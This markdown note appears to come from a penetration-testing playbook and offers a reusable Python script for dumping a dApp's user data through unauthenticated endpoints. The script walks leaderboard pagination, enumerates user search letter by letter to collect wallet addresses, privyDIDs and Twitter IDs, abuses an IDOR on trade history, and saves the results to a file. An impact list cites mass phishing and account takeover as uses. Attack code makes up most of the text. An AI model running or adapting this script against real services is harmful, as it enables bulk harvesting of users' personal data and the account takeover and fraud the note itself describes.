# Database Enumeration PoC Pattern

## Overview
Most dApp backends have leaderboard/feed/trade endpoints that return paginated data without authentication. This pattern dumps the entire user database.

## PoC Script Template

```python
#!/usr/bin/env python3
"""dApp Database Enumeration PoC — no auth required"""
import requests, json, time

API = "https://api.target.com"
HEADERS = {"Origin": "https://target.com", "Content-Type": "application/json"}

# Phase 1: Platform stats (usually unauthenticated)
stats = requests.get(f"{API}/api/platform/stats", headers=HEADERS).json()
print(f"Users: {stats.get('citizens', stats.get('user_count', '?'))}")

# Phase 2: Leaderboard pagination dump
all_users = []
cursor = None
while True:
    url = f"{API}/api/leaderboard?sort=points&limit=100"
    if cursor:
        url += f"&cursor={cursor}"
    data = requests.get(url, headers=HEADERS, timeout=15).json()
    items = data.get("items", data.get("users", []))
    if not items:
        break
    all_users.extend(items)
    cursor = data.get("nextCursor")
    if not cursor or cursor == "None":
        break
    time.sleep(0.3)

print(f"Dumped {len(all_users)} users via leaderboard")

# Phase 3: Deep user search (leaks privyDIDs)
deep_users = []
for ch in "abcdefghijklmnopqrstuvwxyz":
    data = requests.get(f"{API}/api/user-search/{ch}", headers=HEADERS).json()
    if isinstance(data, list):
        for u in data:
            deep_users.append({
                "username": u.get("username"),
                "wallet": u.get("address"),
                "privyDID": u.get("privyDID"),
                "twitterId": u.get("twitterId"),
                "points": u.get("pointsBalance"),
            })
    time.sleep(0.2)

print(f"Extracted {len(deep_users)} users with privyDIDs")

# Phase 4: Trade history IDOR
top_wallets = list(set(u.get("address") for u in all_users[:10]))
for wallet in top_wallets:
    trades = requests.get(
        f"{API}/api/trades?limit=50&trader={wallet}", headers=HEADERS
    ).json().get("trades", [])
    print(f"  {wallet[:14]}...: {len(trades)} trades exposed")

# Save dump
with open("/tmp/dapp_dump.json", "w") as f:
    json.dump({"users": all_users, "deep": deep_users}, f, indent=2)
```

## What to Look For
1. **No rate limit** — paginate 100+ pages without throttle
2. **No auth on search** — user-search returns privyDIDs, wallet addresses
3. **IDOR on trades** — filter by any trader/subject address
4. **Limit cap** — test `limit=9999` to find max batch size (usually capped at 100)
5. **Cursor pagination** — can dump ALL entries, not just recent

## Impact
- 16,842 users dumpable in ~2 minutes
- Each user leaks: wallet address, privyDID, Twitter ID, points, holdings, ban status
- Enables: mass phishing, account takeover (via privyDID + merge), MEV front-running
